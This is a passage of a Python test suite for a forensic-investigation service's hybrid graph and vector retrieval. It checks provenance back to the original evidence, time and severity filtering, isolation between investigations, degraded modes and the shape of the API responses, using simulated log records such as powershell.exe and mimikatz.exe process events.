    original = EVENTS_A[0]
    ev = event_by_rec(db, case, "rec-1")
    assert (ev.process_name, ev.destination_ip, ev.host, ev.user) == (original["process_name"], original["destination_ip"], "HOST-A", "alice")

    # 2. ENTITY extracted from that event
    ps, ip = entity(db, case.id, "process", ev.process_name), entity(db, case.id, "ip", ev.destination_ip)

    # 3. RELATIONSHIP between them, evidenced by that very event
    rel = db.query(Relationship).filter_by(investigation_id=case.id, source_entity_id=ps.id, target_entity_id=ip.id).one()
    assert rel.relationship_type == "connected_to" and rel.source_event_id == ev.id

    # 4. GRAPH retrieval from the query reaches that relationship through the real edge
    gres = GraphRetriever().retrieve(db, GraphRetrievalRequest(investigation_id=case.id, query="what did powershell connect to"), requester_id=case.user_id)
    g = next(x for x in gres.results if x.source_id == rel.id)
    assert (g.seed_entity.id, g.connected_entity.id, g.event.id, g.path_length) == (ps.id, ip.id, ev.id, 1)

    # 5. VECTOR: the relationship was embedded from exactly this text, in this investigation's FAISS index
    text = relationship_to_text(rel, ps, ip)
    vec = db.query(VectorIndexEntry).filter_by(investigation_id=case.id, source_type="relationship", source_id=rel.id).one()
    assert vec.text_sha256 == hashlib.sha256(text.encode()).hexdigest() and vec.event_id == ev.id

    # 6. HYBRID retrieval returns it, found by BOTH legs, with the same links
    ctx = hyb(db, hybrid, embedder, case, "what did powershell connect to", **ALL)
    h = next(r for r in ctx.hybrid_results if r.source_id == rel.id)
    assert h.retrieval_sources == ["semantic", "graph"] and h.content == text
    assert h.provenance.vector_document_id == vec.document_id and h.semantic.vector_id == vec.vector_id
    assert h.provenance.event_id == ev.id and h.provenance.graph_path_relationship_ids == [rel.id]
    assert h.graph.connected_entity.name == "203.0.113.9"

    # 7. ORIGINAL EVIDENCE: the file is byte-identical to what was uploaded, and the record is in it
    evd = db.get(EvidenceFile, h.provenance.evidence_id)
    assert h.provenance.evidence_sha256 == evd.sha256 == hashlib.sha256(case.data).hexdigest()
    assert Path(evd.stored_path).read_bytes() == case.data
    r = client.get(h.provenance.evidence_download_path, headers=case.headers)
    assert r.status_code == 200 and r.content == case.data
    record = next(x for x in json.loads(r.content) if x["id"] == h.provenance.raw_event_id)  # located by raw_event_id
    assert (record["process_name"], record["destination_ip"]) == ("powershell.exe", "203.0.113.9")
    # ...and the context lists this evidence source, listing the event and result
    src = next(s for s in ctx.evidence_sources if s.id == evd.id)
    assert ev.id in src.event_ids and h.result_id in src.result_ids and src.sha256 == evd.sha256


# ======================================================================================================
# 8. Temporal and severity filtering
# ======================================================================================================
def _every_returned_event_id(ctx):
    return ({g.event.id for g in ctx.graph_results} | {r.event_id for r in ctx.semantic_results}
            | {r.event.id for r in ctx.hybrid_results} | {e.id for e in ctx.related_events})


def test_temporal_filter_applies_to_every_leg_inclusively(db, hybrid, embedder, case):
    start, end = datetime(2026, 2, 1, 10, 0, tzinfo=timezone.utc), datetime(2026, 2, 1, 10, 5, tzinfo=timezone.utc)
    ctx = hyb(db, hybrid, embedder, case, "powershell alice", start_time=start, end_time=end, **ALL)
    inside = {e.id for e in events_of(db, case.id) if start <= e.timestamp <= end}
    assert len(inside) == 2 and inside == {event_by_rec(db, case, "rec-1").id, event_by_rec(db, case, "rec-2").id}  # bounds inclusive
    assert ctx.hybrid_results and ctx.graph_results and ctx.semantic_results
    assert _every_returned_event_id(ctx) <= inside
    assert ctx.retrieval_metadata.filters.start_time == start


def test_traversal_does_not_pass_through_events_outside_the_window(db, graph, case):
    chain = "powershell.exe-connected_to-203.0.113.9 ; 203.0.113.9-connected_to-HOST-B"
    assert chain in _paths(gr(db, graph, case, "powershell", max_depth=2))
    only_early = GraphFilters(end_time=datetime(2026, 2, 1, 10, 6, tzinfo=timezone.utc))  # rec-3 (10:10) is outside
    r = graph.retrieve(db, GraphRetrievalRequest(investigation_id=case.id, query="powershell", max_depth=3, filters=only_early), requester_id=case.user_id)
    assert chain not in _paths(r) and "HOST-B" not in {g.connected_entity.name for g in r.results if g.connected_entity}


def test_events_without_a_timestamp_never_satisfy_a_time_bound(db, graph, case):
    ev = event_by_rec(db, case, "rec-2")
    ev.timestamp = None
    db.commit()
    r = graph.retrieve(db, GraphRetrievalRequest(investigation_id=case.id, query="powershell", max_depth=1,
                       filters=GraphFilters(start_time=datetime(2020, 1, 1, tzinfo=timezone.utc))), requester_id=case.user_id)
    assert ev.id not in {g.event.id for g in r.results} and r.results
    unfiltered = gr(db, graph, case, "powershell", max_depth=1)
    assert ev.id in {g.event.id for g in unfiltered.results}


def test_severity_filter_applies_to_every_leg(db, hybrid, embedder, case):
    sevs = {e.severity for e in events_of(db, case.id)}
    assert len(sevs) >= 2, sevs
    for chosen in sorted(sevs):
        ctx = hyb(db, hybrid, embedder, case, "powershell alice HOST-B", severity=[chosen], **ALL)
        expected = {e.id for e in events_of(db, case.id) if e.severity == chosen}
        assert ctx.hybrid_results and _every_returned_event_id(ctx) <= expected
        assert {r.event.severity for r in ctx.hybrid_results} == {chosen}
    multi = hyb(db, hybrid, embedder, case, "powershell alice HOST-B", severity=sorted(sevs), **ALL)
    assert _every_returned_event_id(multi) <= {e.id for e in events_of(db, case.id)}


@pytest.mark.parametrize("flt", [{"host": "host-b"}, {"user": "ALICE"}, {"event_type": "process_creation"}, {"source_type": ["relationship"]}, {"source_type": ["forensic_event"]}])
def test_other_filters_apply_to_both_legs(db, hybrid, embedder, case, flt):
    ctx = hyb(db, hybrid, embedder, case, "powershell alice HOST-B bob", **ALL, **flt)
    assert ctx.hybrid_results
    for r in ctx.hybrid_results:
        ev = db.get(ForensicEvent, r.event.id)
        if "host" in flt: assert ev.host.lower() == flt["host"]
        if "user" in flt: assert ev.user.lower() == flt["user"].lower()
        if "event_type" in flt: assert ev.event_type == flt["event_type"]
        if "source_type" in flt: assert r.source_type == flt["source_type"][0]
    assert all(g.source_type == flt["source_type"][0] for g in ctx.graph_results) if "source_type" in flt else True


def test_a_filter_matching_nothing_is_an_honest_empty_result(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, "powershell", host="NO-SUCH-HOST", **ALL)
    assert ctx.hybrid_results == [] and ctx.retrieval_metadata.empty_reason == "no_semantic_or_graph_results"
    assert ctx.related_entities == ctx.related_events == ctx.related_relationships == ctx.evidence_sources == []
    assert ctx.retrieval_metadata.semantic.reason == "no_documents_match_filters"
    assert ctx.retrieval_metadata.graph.reason == "no_graph_results_after_traversal_and_filters"


# ======================================================================================================
# 9. Investigation isolation (mandatory)
# ======================================================================================================
def test_retrieval_in_A_never_returns_anything_from_B_and_vice_versa(db, hybrid, embedder, graph, build_case, make_user):
    user = make_user()
    a, b = build_case(BYTES_A, user=user), build_case(BYTES_B, user=user)  # SAME owner, same entity names
    ids_a, ids_b = ids_of(db, a.id), ids_of(db, b.id)
    assert ids_a and ids_b and not ids_a & ids_b
    for q in (Q, "alice powershell HOST-A 203.0.113.9", f"{DOMAIN_B} {H_B} mimikatz HOST-Z", "alice"):
        for mine, theirs, other_ids, forbidden in ((a, b, ids_b, B_ONLY_STRINGS), (b, a, ids_a, [H_A, DOMAIN_A, "rec-1", "rec-3", "HOST-B", "bob"])):
            ctx = hyb(db, hybrid, embedder, mine, q, **ALL, graph_max_depth=4)
            dumped = ctx.model_dump(mode="json")
            strings = all_strings(dumped)
            assert not strings & other_ids, f"leaked id(s) {strings & other_ids}"
            scrubbed = {k: v for k, v in dumped.items() if k != "query"}  # the query text is echoed by design
            scrubbed["retrieval_metadata"]["graph"].pop("unresolved_query_entities")  # ...and so are its unresolved tokens
            blob = json.dumps(scrubbed)
            if mine is a:  # B-only content must be absent from A's context (and the investigation stamp is A's)
                for s in forbidden:
                    # short record ids ("b-1") are checked as whole strings: as substrings they collide with UUIDs
                    assert (s not in strings) if len(s) <= 4 else (s not in blob), s
            assert {r.investigation_id for r in ctx.hybrid_results} <= {mine.id}
            assert ctx.investigation.id == mine.id
            g = gr(db, graph, mine, q, max_depth=4)
            assert not all_strings(g.model_dump(mode="json")) & other_ids


def test_graph_and_vector_content_of_the_other_investigation_is_unreachable_by_name(db, hybrid, embedder, build_case, make_user):
    user = make_user()
    a, b = build_case(BYTES_A, user=user), build_case(BYTES_B, user=user)
    # Name things that exist ONLY in B while querying A.
    ctx = hyb(db, hybrid, embedder, a, f"mimikatz HOST-Z zed {DOMAIN_B} {H_B} 198.51.100.77", **ALL)
    assert ctx.retrieval_metadata.graph.reason == "no_query_entities_resolved" and ctx.graph_results == []
    assert {u.text for u in ctx.retrieval_metadata.graph.unresolved_query_entities} >= {"198.51.100.77", H_B}
    assert not (all_strings(ctx.model_dump(mode="json")) & ids_of(db, b.id))
    retrieved = {k: v for k, v in ctx.model_dump(mode="json").items() if k != "query"}  # query text is echoed by design
    assert "mimikatz" not in json.dumps(retrieved).lower()
    assert not db.query(Entity).filter(Entity.investigation_id == a.id, Entity.name.in_(["mimikatz.exe", "HOST-Z"])).count()  # nothing fabricated in A


def test_explicit_seed_ids_from_another_investigation_are_rejected(db, graph, build_case, make_user):
    user = make_user()
    a, b = build_case(BYTES_A, user=user, index=False), build_case(BYTES_B, user=user, index=False)
    foreign = entity(db, b.id, "process", "mimikatz.exe")
    r = graph.retrieve(db, GraphRetrievalRequest(investigation_id=a.id, seed_entity_ids=[foreign.id]), requester_id=a.user_id)
    assert r.results == [] and r.seeds == [] and r.stats.rejected_seed_entity_ids == [foreign.id]
    mixed = graph.retrieve(db, GraphRetrievalRequest(investigation_id=a.id, seed_entity_ids=[foreign.id, entity(db, a.id, "user", "alice").id]), requester_id=a.user_id)
    dumped = mixed.model_dump(mode="json")
    dumped["stats"].pop("rejected_seed_entity_ids")  # the caller's own input, echoed back so it can see what was refused
    assert mixed.results and not all_strings(dumped) & ids_of(db, b.id)
    assert mixed.stats.rejected_seed_entity_ids == [foreign.id]


def test_corrupt_cross_investigation_references_are_never_followed(db, graph, build_case, make_user):
    user = make_user()
    a, b = build_case(BYTES_A, user=user, index=False), build_case(BYTES_B, user=user, index=False)
    alice_a, b_ps = entity(db, a.id, "user", "alice"), entity(db, b.id, "process", "mimikatz.exe")
    ev_a, ev_b = event_by_rec(db, a, "rec-1"), event_by_rec(db, b, "b-2")
    # (1) an A relationship whose far endpoint is a B entity; (2) an A relationship evidenced by a B event
    db.add(Relationship(investigation_id=a.id, source_entity_id=alice_a.id, target_entity_id=b_ps.id, relationship_type="connected_to", source_event_id=ev_a.id))
    carol_a = entity(db, a.id, "user", "carol")
    db.add(Relationship(investigation_id=a.id, source_entity_id=alice_a.id, target_entity_id=carol_a.id, relationship_type="connected_to", source_event_id=ev_b.id))
    db.commit()
    r = gr(db, graph, a, "alice", max_depth=3)
    assert r.stats.foreign_references_skipped >= 2
    leaked = all_strings(r.model_dump(mode="json")) & ids_of(db, b.id)
    assert not leaked and "carol" not in {g.connected_entity.name for g in r.results if g.connected_entity}


def test_isolation_safeguard_rejects_a_tampered_context(db, hybrid, embedder, build_case, make_user):
    user = make_user()
    a, b = build_case(BYTES_A, user=user), build_case(BYTES_B, user=user, index=False)
    ctx = hyb(db, hybrid, embedder, a, **ALL)
    hybrid._verify_isolation(db, a.id, ctx)  # a genuine context passes
    foreign_entity = entity(db, b.id, "process", "mimikatz.exe")
    bad = ctx.model_copy(deep=True)
    bad.related_entities[0].id = foreign_entity.id
    with pytest.raises(IsolationViolationError):
        hybrid._verify_isolation(db, a.id, bad)
    bad2 = ctx.model_copy(deep=True)
    bad2.hybrid_results[0].investigation_id = b.id
    with pytest.raises(IsolationViolationError):
        hybrid._verify_isolation(db, a.id, bad2)
    bad3 = ctx.model_copy(deep=True)
    bad3.evidence_sources[0].id = db.query(EvidenceFile).filter_by(investigation_id=b.id).one().id
    with pytest.raises(IsolationViolationError):
        hybrid._verify_isolation(db, a.id, bad3)


def test_access_control_is_enforced_before_any_retrieval(db, hybrid, graph, embedder, case, make_user):
    stranger = make_user()
    with pytest.raises(InvestigationAccessDeniedError):
        hybrid.retrieve(db, request(case.id), requester_id=stranger.id, embedder=embedder)
    with pytest.raises(InvestigationAccessDeniedError):
        graph.retrieve(db, GraphRetrievalRequest(investigation_id=case.id, query="alice"), requester_id=stranger.id)
    with pytest.raises(InvestigationNotFoundError):
        hybrid.retrieve(db, request("22222222-2222-4222-8222-222222222222"), requester_id=case.user_id, embedder=embedder)


# ======================================================================================================
# 10. No-result, missing graph, missing vector index
# ======================================================================================================
def test_no_result_query_is_an_honest_empty_context(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, "totally unrelated words", min_score=1.0, top_k=5)
    m = ctx.retrieval_metadata
    assert ctx.hybrid_results == [] and ctx.semantic_results == [] and ctx.graph_results == []
    assert m.empty_reason == "no_semantic_or_graph_results" and not m.degraded
    assert (m.semantic.status, m.semantic.reason) == ("empty", "no_results_above_min_score")
    assert (m.graph.status, m.graph.reason) == ("empty", "no_query_entities_resolved")
    assert m.fusion.merged_candidates == 0 == m.fusion.returned
    assert ctx.investigation.id == case.id and ctx.query.text == "totally unrelated words"


def test_missing_graph_degrades_to_semantic_only_and_says_so(db, hybrid, embedder, idx, case):
    db.query(Relationship).filter_by(investigation_id=case.id).delete()
    db.query(Entity).filter_by(investigation_id=case.id).delete()
    db.commit()
    idx.sync(db, case.id, embedder)  # the index no longer holds relationship documents
    ctx = hyb(db, hybrid, embedder, case, "powershell alice", **ALL)
    m = ctx.retrieval_metadata
    assert (m.graph.status, m.graph.reason, m.degraded) == ("unavailable", "investigation_graph_empty", True)
    assert m.semantic.status == "ok" and ctx.hybrid_results and ctx.graph_results == []
    assert all(r.retrieval_sources == ["semantic"] and r.source_type == "forensic_event" for r in ctx.hybrid_results)


def test_missing_vector_index_degrades_to_graph_only_and_says_so(db, hybrid, embedder, build_case):
    c = build_case(index=False)
    ctx = hyb(db, hybrid, embedder, c, "powershell alice", top_k=10)
    m = ctx.retrieval_metadata
    assert (m.semantic.status, m.semantic.reason, m.degraded) == ("unavailable", "vector_index_missing", True)
    assert m.graph.status == "ok" and ctx.semantic_results == [] and ctx.hybrid_results
    assert all(r.retrieval_sources == ["graph"] and r.semantic is None and r.scores.semantic_score == 0 for r in ctx.hybrid_results)
    assert all(r.provenance.vector_document_id is None and r.provenance.evidence_sha256 for r in ctx.hybrid_results)


def test_unusable_vector_index_variants_each_degrade_with_a_specific_reason(db, hybrid, graph, embedder, idx, case, tiny_model_dir_copy):
    class Exploding(EmbeddingService):
        def embed_texts(self, texts):
            raise EmbeddingError("simulated embedding failure")

    broken = Exploding(model_name=embedder._model_name, device="cpu", batch_size=8)
    broken.load()
    assert hyb(db, hybrid, broken, case, "powershell").retrieval_metadata.semantic.reason == "embedding_failed"

    other = EmbeddingService(model_name=tiny_model_dir_copy, device="cpu", batch_size=8)
    other.load()  # same weights, different model id -> index built by another model
    ctx = hyb(db, hybrid, other, case, "powershell")
    assert ctx.retrieval_metadata.semantic.reason == "vector_index_incompatible" and ctx.hybrid_results

    ev = event_by_rec(db, case, "rec-1")
    ev.command_line = "changed after indexing"
    db.commit()
    stale = hyb(db, hybrid, embedder, case, "powershell", **ALL)
    assert stale.retrieval_metadata.semantic.reason == "vector_index_inconsistent" and stale.retrieval_metadata.degraded
    assert stale.hybrid_results and all(r.semantic is None for r in stale.hybrid_results)  # no stale score is ever used


def test_when_neither_leg_can_search_it_is_an_error_not_an_empty_result(client, db, hybrid, embedder, make_user, login):
    user = make_user()
    headers = login(user.email)
    inv_id = client.post("/api/investigations", json={"case_name": "Empty"}, headers=headers).json()["id"]
    with pytest.raises(HybridRetrievalUnavailableError) as exc:
        hybrid.retrieve(db, request(inv_id, "anything"), requester_id=user.id, embedder=embedder)
    assert exc.value.semantic.reason == "vector_index_missing" and exc.value.graph.reason == "investigation_graph_empty"


# ======================================================================================================
# 11. Structured context (Phase 3 handoff object)
# ======================================================================================================
def test_context_has_exactly_the_documented_shape(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, **ALL)
    data = ctx.model_dump(mode="json")
    assert set(data) == {
        "schema_version", "query", "investigation", "semantic_results", "graph_results", "hybrid_results",
        "related_entities", "related_events", "related_relationships", "evidence_sources", "retrieval_metadata",
    }
    assert set(data["retrieval_metadata"]) >= {"hybrid", "semantic", "graph", "fusion", "filters", "empty_reason", "degraded"}
    assert StructuredForensicContext.model_validate_json(json.dumps(data)) == ctx  # lossless JSON round trip
    # No generated prose: no answer/summary/narrative/analysis field anywhere in the object.
    def keys(o):
        if isinstance(o, dict):
            for k, v in o.items():
                yield k
                yield from keys(v)
        elif isinstance(o, list):
            for v in o:
                yield from keys(v)
    banned = {"answer", "summary", "narrative", "analysis", "conclusion", "explanation", "verdict", "findings"}
    assert not banned & set(keys(data))


def test_context_is_deterministic(db, hybrid, embedder, case):
    a = hyb(db, hybrid, embedder, case, top_k=7, min_score=0.0).model_dump_json()
    b = hyb(db, hybrid, embedder, case, top_k=7, min_score=0.0).model_dump_json()
    assert a == b


def test_related_records_are_complete_unique_and_consistent(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, top_k=10, min_score=0.0, graph_max_depth=3)
    for coll in (ctx.related_entities, ctx.related_events, ctx.related_relationships, ctx.evidence_sources):
        ids = [x.id for x in coll]
        assert len(ids) == len(set(ids))
    ent = {e.id: e for e in ctx.related_entities}
    ev = {e.id: e for e in ctx.related_events}
    rel = {r.id: r for r in ctx.related_relationships}
    evd = {e.id: e for e in ctx.evidence_sources}
    rids = {r.result_id for r in ctx.hybrid_results}
    for r in ctx.hybrid_results:
        assert r.event.id in ev and r.evidence.id in evd and r.result_id in ev[r.event.id].result_ids
        assert set(r.provenance.graph_path_entity_ids) <= set(ent) and set(r.provenance.graph_path_relationship_ids) <= set(rel)
        if r.source_type == "relationship":
            assert r.source_id in rel
    for e in ctx.related_entities:
        assert set(e.result_ids) <= rids and e.roles
        row = db.get(Entity, e.id)
        assert (row.entity_type, row.name) == (e.entity_type, e.name)
    seeds = [e for e in ctx.related_entities if "seed" in e.roles]
    assert seeds and all(e.min_path_length == 0 for e in seeds)
    for x in ctx.related_relationships:
        row = db.get(Relationship, x.id)
        assert (row.source_entity_id, row.target_entity_id) == (x.source_entity.id, x.target_entity.id)
        assert x.source_event_id in ev
    for s in ctx.evidence_sources:
        assert set(s.event_ids) <= set(ev) and db.get(EvidenceFile, s.id).sha256 == s.sha256
    for e in ctx.related_events:  # facts only: persisted attributes, no raw payload
        assert not hasattr(e, "raw_event")


# ======================================================================================================
# 12. API
# ======================================================================================================
@pytest.fixture()
def api_embedder(embedder):
    app.dependency_overrides[get_embedder] = lambda: embedder
    yield embedder
    app.dependency_overrides.pop(get_embedder, None)


def _url(inv_id):
    return f"/api/investigations/{inv_id}/hybrid-retrieval"


def test_api_returns_the_structured_context(client, case, api_embedder):
    r = client.post(_url(case.id), json={"query": Q, "top_k": 4, "min_score": 0.0, "graph_max_depth": 2}, headers=case.headers)
    assert r.status_code == 200, r.text
    body = r.json()
    ctx = StructuredForensicContext.model_validate(body)
    assert len(ctx.hybrid_results) == 4 and ctx.query.graph_max_depth == 2 and ctx.investigation.id == case.id
    assert body["hybrid_results"][0]["provenance"]["evidence_download_path"].startswith("/api/evidence/")


def test_api_error_codes_are_distinguishable(client, make_user, login, case, api_embedder):
    assert client.post(_url(case.id), json={"query": "x"}).status_code == 401
    intruder = login(make_user().email)
    r = client.post(_url(case.id), json={"query": "x"}, headers=intruder)
    assert (r.status_code, r.json()["detail"]["code"]) == (403, "investigation_access_denied")
    r = client.post(_url("33333333-3333-4333-8333-333333333333"), json={"query": "x"}, headers=case.headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (404, "investigation_not_found")
    for bad in ({"query": ""}, {"query": "x", "top_k": 0}, {"query": "x", "graph_max_depth": 5}, {"query": "x", "bogus": 1}, {"query": "x", "severity": ["nope"]}):
        assert client.post(_url(case.id), json=bad, headers=case.headers).status_code == 422, bad


def test_api_missing_index_is_a_200_degraded_context_and_nothing_to_search_is_409(client, build_case, api_embedder, make_user, login):
    c = build_case(index=False)
    r = client.post(_url(c.id), json={"query": "powershell alice"}, headers=c.headers)
    assert r.status_code == 200 and r.json()["retrieval_metadata"]["degraded"] is True
    assert r.json()["retrieval_metadata"]["semantic"]["reason"] == "vector_index_missing"
    h = login(make_user().email)
    inv = client.post("/api/investigations", json={"case_name": "Empty"}, headers=h).json()["id"]
    r = client.post(_url(inv), json={"query": "anything"}, headers=h)
    assert (r.status_code, r.json()["detail"]["code"]) == (409, "retrieval_unavailable")


def test_api_cross_investigation_isolation(client, build_case, make_user, api_embedder, db):
    user = make_user()
    a, b = build_case(BYTES_A, user=user), build_case(BYTES_B, user=user)
    r = client.post(_url(a.id), json={"query": "alice powershell HOST-A 203.0.113.9", "min_score": 0.0, "top_k": 50, "graph_max_depth": 4}, headers=a.headers)
    assert r.status_code == 200
    assert not all_strings(r.json()) & ids_of(db, b.id) and "mimikatz" not in r.text


# ======================================================================================================
# 13. Scope guards: retrieval only
# ======================================================================================================
def test_retrieval_package_has_no_llm_or_agent_dependencies():
    root = Path(__file__).resolve().parents[1] / "app"
    files = list((root / "services" / "retrieval").glob("*.py")) + [root / "schemas" / "hybrid_retrieval.py", root / "api" / "hybrid_retrieval.py"]
    pat = re.compile(r"^\s*(?:import|from)\s+(?:openai|anthropic|langchain\w*|langgraph|litellm|app\.agents)\b", re.M)
    for f in files:
        assert not pat.search(f.read_text()), f.name
    from app.agents.graph_agent import GraphAgent
    from app.agents.orchestrator import AgentOrchestrator

    with pytest.raises(NotImplementedError):  # agents / orchestration remain unimplemented (Phase 3+)
        GraphAgent().run("x")
    assert not [m for m in dir(AgentOrchestrator) if m in ("retrieve", "hybrid_retrieve")]
